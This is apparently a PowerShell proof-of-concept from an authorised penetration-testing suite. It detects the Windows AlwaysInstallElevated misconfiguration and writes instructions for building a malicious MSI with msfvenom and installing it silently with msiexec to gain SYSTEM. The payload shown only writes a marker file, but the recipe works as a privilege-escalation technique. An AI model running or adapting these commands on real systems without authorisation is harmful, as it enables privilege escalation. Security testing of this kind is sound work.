# PoC: AlwaysInstallElevated — generates WiX-style MSI instructions, benign marker MSI stub
. "$PSScriptRoot\..\_common.ps1"
Write-Host "`n[04] AlwaysInstallElevated PoC`n" -ForegroundColor Cyan

if (-not (& "$PSScriptRoot\check.ps1")) {
    Write-PocResult "Not vulnerable" "OK"
    exit 0
}

$msiDir = Join-Path $env:TEMP "privesc_msi_poc"
New-Item -ItemType Directory -Path $msiDir -Force | Out-Null
$marker = Join-Path $msiDir "install-elevated-proof.txt"
Set-Content $marker @"
AlwaysInstallElevated PoC Instructions (Authorised Test)
========================================================
1. Build MSI with action to create C:\ProgramData\PrivEscPOC\proof.txt as SYSTEM
2. Example using msfvenom (ROE permitting):
   msfvenom -p windows/x64/exec CMD='cmd /c echo PWNED > C:\ProgramData\PrivEscPOC\proof.txt' -f msi -o poc.msi
3. Install: msiexec /quiet /i poc.msi

This file confirms detection only — MSI not auto-built.
"@
$proof = Write-PocProof -Scenario "04-always-install-elevated" -Extra "Instructions: $marker"
Write-PocResult "VULN: AlwaysInstallElevated — see $marker" "VULN"
Write-PocResult "Detection marker: $proof" "INFO"